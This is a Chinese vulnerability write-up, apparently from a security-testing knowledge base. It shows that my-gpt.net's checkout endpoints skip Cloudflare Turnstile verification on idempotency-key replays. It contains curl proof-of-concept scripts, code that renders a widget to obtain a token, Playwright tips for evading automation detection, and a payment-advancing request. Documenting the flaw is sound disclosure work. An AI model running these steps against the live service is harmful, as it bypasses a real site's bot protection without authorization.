# 幂等键命中路径把 Turnstile siteverify 整层跳过（my-gpt.net 结账域，双端点）

## 0. 一句话结论

结账域的**幂等键命中分支在进入 Turnstile 校验之前就短路返回**。首次建单成功拿到
`(x-checkout-key, x-checkout-browser, body)` 三元组后，**不带 token / 空 token / 1 字符 / 100 字符伪造 token**
重放全部 201（或 201 幂等回吐），且回完整订单对象（含 `orderNo` + `lookupCode`）。

阴性对照严格绑定三元组：换 `x-checkout-key` 或换 `x-checkout-browser` 任一项 → 403；同 key+browser 但改 body → 409。

⇒ 危害边界是**「人机校验纵深防御缺失」**，不是跨用户访问控制缺失（验证者只能重放自己建过的单）。
它推翻了「Turnstile 在该站强制不可绕过」的判定，并让验证者可以零成本反复读回自己订单的 `lookupCode` 去推进支付链路。

已实测两个端点同款短路：
| 端点 | 产品 | 短路表现 |
|---|---|---|
| `POST /api/payments/preflight` | plus-direct 等订阅档 | 无/空/1 字符/100 字符假 token 全 201，同 orderNo+lookupCode |
| `POST /api/sms/orders/pay` | sms-onetime 接码档 | 无 token 头仍 201，同 orderNo `MG...`+同 lookupCode，耗时 2.173s→0.744s |

## 1. 前置条件（缺一不可）

1. 零账号 / 零 Cookie / 零后台会话，匿名可达。
2. **一枚真实 Turnstile token 必须先拿到一次**（只有首发生成订单需要）：
   - `GET /api/payments/checkout-config` 匿名直接回 siteKey：`{"required":true,"siteKey":"0x4AAAAAAEOvSaaJXhsd8ffW"}`
   - 打开 `https://<host>/checkout`（页面已加载 `window.turnstile`，但原生 widget 的 iframe 可能全程不挂载），在页面上下文自建 widget：
     ```js
     window.turnstile.render(host, {sitekey:'<siteKey>', action:'checkout', appearance:'always',
                                   callback: t => window.__t = t})
     ```
   - 实测 11.9s 产出 794 字符 token；45s 后回 error-callback=300030，但不影响已发出的 token。
   - token 一次性：同一 token 第二次打 preflight（即使换全新 UUID 双头）→ 403 `CHECKOUT_CHALLENGE_FAILED`；
     `turnstile.reset` 后重新渲染可无限次再取（渲染次数不受限）。
   - SMS 档需另加一枚 **verified 身份 Cookie** `__Secure-mygpt-sms-identity`（由 `/api/sms/identity/send` + `/verify` 合法获取，30 天有效）。
3. 一对自造的 36 字符 UUID 作为 `x-checkout-key` / `x-checkout-browser`（服务端只校验格式）。
4. 请求头 `Origin: https://<host>`；`Content-Type: application/json`。
5. 全程 `curl --noproxy '*'` 直连（该站走平台 mitm 代理恒 CONNECT 502 / 改写响应 = 最常见假阴性）。

## 2. 复现步骤

### ① 首发生成订单（消耗那枚真 token）

```bash
H=https://<host>; J='Content-Type: application/json'
KEY=<自造UUID4>; BROW=<自造UUID4>
BODY='{"productId":"plus-direct","fullSessionJson":"{\"user\":{\"email\":\"<自有邮箱>\"}}","contactPhone":"13800138000"}'

curl -sS --noproxy '*' -D - -o r1.json -X POST "$H/api/payments/preflight" \
  -H "$J" -H "Origin: $H" \
  -H "x-checkout-key: $KEY" -H "x-checkout-browser: $BROW" \
  -H "x-checkout-turnstile: <794字符真实token>" \
  --data "$BODY" -w '\n[%{http_code} %{size_download}B]\n'
# 期望 201：{"order":{"orderNo":"...","status":"AWAITING_PAYMENT",...},"lookupCode":"...","payment":{...}}
```

记下 `orderNo`、`lookupCode`、`amountCents`、`expiresAt`。

### ② 核心：用同一个三元组无 token 重放

四个变体，唯一变量是 `x-checkout-turnstile` 头：

| 变体 | 头 | 期望 |
|---|---|---|
| A | 完全不带该头 | 201，同 orderNo / lookupCode |
| B | `x-checkout-turnstile:`（空值） | 201，同上 |
| C | `x-checkout-turnstile: a` | 201，同上 |
| D | `x-checkout-turnstile: XXXXXXXX...`（100 字符） | 201，同上 |

```bash
for T in OMIT EMPTY ONE HUNDRED; do
  case $T in
    OMIT)    HOPT=();;
    EMPTY)   HOPT=(-H 'x-checkout-turnstile: ');;
    ONE)     HOPT=(-H 'x-checkout-turnstile: a');;
    HUNDRED) HOPT=(-H "x-checkout-turnstile: $(printf 'X%.0s' {1..100})");;
  esac
  curl -sS --noproxy '*' -o "r_$T.json" -w "$T [%{http_code} %{size_download}B]\n" \
    -X POST "$H/api/payments/preflight" -H "$J" -H "Origin: $H" \
    -H "x-checkout-key: $KEY" -H "x-checkout-browser: $BROW" "${HOPT[@]}" --data "$BODY"
  grep -o '"lookupCode":"[^"]*"' "r_$T.json"
done
```

### ③ 阴性对照（证明不是「任何 token 都给过」的假阳性）

```bash
# 换新 key、同 browser → 403 / 165B CHECKOUT_CHALLENGE_FAILED
# 同 key、换新 browser → 403 / 165B
# 全新 key + 全新 browser + 100 字符假 token → 403 / 165B
curl -sS --noproxy '*' -o r_neg.json -w '[%{http_code} %{size_download}B]\n' \
  -X POST "$H/api/payments/preflight" -H "$J" -H "Origin: $H" \
  -H "x-checkout-key: $(uuidgen)" -H "x-checkout-browser: $(uuidgen)" \
  -H "x-checkout-turnstile: $(printf 'X%.0s' {1..100})" --data "$BODY"
```

### ④ body 变更检测（限定危害边界）

同 key+browser，把 `productId` 改成别的值、或把邮箱改掉 → **409 / 121B** `CHECKOUT_REQUEST_CHANGED`
（`{"error":{"code":"CHECKOUT_REQUEST_CHANGED","message":"商品或资料已修改，请重新提交当前购买操作。"}}`）。
⇒ 无法借短路读取或篡改他人/其他内容的订单。

### ⑤ 危害落地（读回订单凭据后推进支付，零付款）

```bash
curl -sS --noproxy '*' -X POST "$H/api/payments/<orderNo>/prepare" \
  -H "$J" -H "Origin: $H" \
  --data '{"paymentMethod":"ALIPAY","lookupCode":"<lookupCode>","termsAccepted":true}'
# 200：{"payment":{"provider":"<聚合收单>","state":"WAITING","outTradeNo":"...","payType":"jump",
#       "qrCodePayload":"https://<收单域>/pay/submit/<id>/"}}
```

## 3. 判据表

| 观测 | 含义 |
|---|---|
| 同三元组 + 任意/无 token → 201 且回同一 `orderNo`+`lookupCode` | 幂等命中分支在 siteverify 之前短路，**挑战层完全未执行**（不是"校验宽松"） |
| 换任一 UUID → 403 `CHECKOUT_CHALLENGE_FAILED` | 短路严格绑定 key+browser 双 UUID，非"任意请求都放行" |
| 同 key+browser 改 body → 409 `CHECKOUT_REQUEST_CHANGED` | 服务端做 body 变更检测，作用域锁死在原订单内容 |
| 同 token 第二次（换新双头）→ 403 | token 本身一次性；绕过点在幂等命中，不在 token 复用 |

## 4. 失败时的常见原因

1. **第一次建单就没成功** → 后面全是假象。先确认首发生成拿到 201 + `lookupCode`；若 403
   `CHECKOUT_CHALLENGE_REQUIRED`/`CHECKOUT_CHALLENGE_FAILED`，是 token 没取到或已过期（token 一次性且短命）。
2. **自建 widget 拿不到 token** → 必须 headful Chromium（Playwright `headless=False`，不覆盖 UA，
   `ignore_default_args=['--enable-automation']`），并已在目标页面上下文；headless 或平台 browser MCP 实测 190s 内 0 token。
3. **UUID 格式不对** → 必须是 36 字符标准 UUID（含连字符）；非 UUID 会直接 403/400。
4. **改了 body 却期望 201** → 409 `CHECKOUT_REQUEST_CHANGED` 是设计行为，不是失败；逐字节还原原始 body
   （含 JSON 字段顺序、空格可能也参与哈希）再试。
5. **走了代理** → 响应被改写或 TLS 失败，全阴性假结论。必须 `--noproxy '*'`。
6. **把本站当"任意 token 都能建单"** → 错。首单仍需真 token，本条只覆盖"幂等命中后"这一段；
   不要把结论超卖成"Turnstile 全面失效"。
7. **跨端点复用 key** → sms 单的 key 打 `/api/payments/preflight` 与 `/api/sms/orders` 均 403/165B，三元组不跨端点。

## 5. 与库内相邻条目的区别

- kb#27842 `my-gpt-preflight-account-layer-shallow-email-only-validation`：讲**账号资料层只验 email**（400→403 跃迁），
  结论明确写到「Turnstile siteverify 仍真实生效」。本条正是在其后发现的**例外路径**：幂等命中时 siteverify 不再执行。两者互补，不重复。
- kb#28063 `cloudflare-turnstile-自建-widget`：讲**如何稳定取真 token**（首单前置），本条讲 token 层被短路，利用点不同。
- kb#27803 `my-gpt-sms-card-status-cdk-noformat-noratelimit-enum`：同站 SMS 域但讲兑换凭证枚举，与本条端点/机理不同。

---

## 6. 第二个端点：`POST /api/sms/orders/pay` 的同款短路（task#215 / finding#3178）

### 6.1 请求形态

```bash
H=https://<host>; J='Content-Type: application/json'
KEY=<UUID4>; BROW=<UUID4>
BODY='{"productId":"sms-onetime","contactPhone":"13700011201","contactType":"phone","termsAccepted":true}'
# 另需 __Secure-mygpt-sms-identity=<verified 身份 Cookie>（匿名不可得，须走 /api/sms/identity/send+verify）

# ① 基线：带真 Turnstile token（794 字符）
curl -sS --noproxy '*' -D - -o p1.json -X POST "$H/api/sms/orders/pay" \
  -H "$J" -H "Origin: $H" \
  -H "x-checkout-key: $KEY" -H "x-checkout-browser: $BROW" \
  -H "x-checkout-turnstile: <794字符真token>" \
  -H "Cookie: __Secure-mygpt-sms-identity=<SID>" --data "$BODY" \
  -w '\n[%{http_code} %{size_download}B %{time_total}s]\n'
# 201 / 295B / T=2.173s
# {"order":{"orderNo":"MG20261112ZHB7L84G","amountCents":1000,"status":"AWAITING_PAYMENT",
#           "createdAt":"2026-11-12T18:07:16.882Z"},"lookupCode":"GF7PWYBZELCX"}

# ② 漏洞本体：同 key+browser+body，删掉 x-checkout-turnstile 头
curl -sS --noproxy '*' -o p4.json -X POST "$H/api/sms/orders/pay" \
  -H "$J" -H "Origin: $H" \
  -H "x-checkout-key: $KEY" -H "x-checkout-browser: $BROW" \
  -H "Cookie: __Secure-mygpt-sms-identity=<SID>" --data "$BODY" \
  -w '\n[%{http_code} %{size_download}B %{time_total}s]\n'
# 若人机校验每次都强制，应 403 CHECKOUT_CHALLENGE_REQUIRED
# 实测：201 / 295B / T=0.744s，同一 orderNo MG20261112ZHB7L84G、同一 lookupCode GF7PWYBZELCX、同一 createdAt
# ⇒ 幂等命中在 siteverify 之前短路；耗时从 2.173s 掉到 0.744s 是「挑战层没执行」的旁证

# ③ 短路边界：同 key/browser，改 contactPhone → 409
curl -sS --noproxy '*' -o p5.json -X POST "$H/api/sms/orders/pay" \
  -H "$J" -H "Origin: $H" \
  -H "x-checkout-key: $KEY" -H "x-checkout-browser: $BROW" \
  -H "Cookie: __Secure-mygpt-sms-identity=<SID>" \
  --data '{"productId":"sms-onetime","contactPhone":"13700011299","contactType":"phone","termsAccepted":true}' \
  -w '\n[%{http_code} %{size_download}B]\n'
# 409 / 121B {"error":{"code":"CHECKOUT_REQUEST_CHANGED","message":"商品或资料已修改，请重新提交当前购买操作。"}}
```

### 6.2 影响上限的实测反证（定级 low 的依据）

被短路暴露的订单数据本身**零凭据可读**——不需要 cookie / token / 幂等键：

```bash
curl -sS --noproxy '*' -X POST "$H/api/sms/orders/lookup" -H "$J" -H "Origin: $H" \
  --data '{"orderNo":"MG20261112ZHB7L84G","lookupCode":"GF7PWYBZELCX"}'
# 200 / 208B {"order":{"orderNo":"MG20261112ZHB7L84G","amountCents":1000,"status":"AWAITING_PAYMENT"},"cardCode":null}
```
⇒ 该短路**未给出超出公开查询接口的额外能力**：既不能新建订单（改 body 即 409），也不能推进支付状态，
只是把自己已建订单的回吐缓存读出来。故定级 low（业务逻辑/人机校验纵深缺失，不是访问控制缺陷）。

### 6.3 判读要点（SMS 端点与 preflight 的差异）
- 前置多一个 `__Secure-mygpt-sms-identity`（verified 身份 Cookie），**不是完全匿名**；preflight 才是纯匿名。
- 返回体是 295B 的 `{"order":{...},"lookupCode":...}`（无 `paymentMethods` 字段，preflight 版是 656/732B 带 payment 段）。
- `x-checkout-key` 取值里含连字符与 `econtrol channel` 字样也会被接受（服务端只当不透明字符串），
  不要因为 key 长相异常就怀疑幂等是否生效——判据只看「同 orderNo + 同 lookupCode + 改 body 变 409」。
- 耗时（2.173s → 0.744s）只是旁证，不能单独当判据；主判据是「无 token 头仍 201 且回吐同一订单」。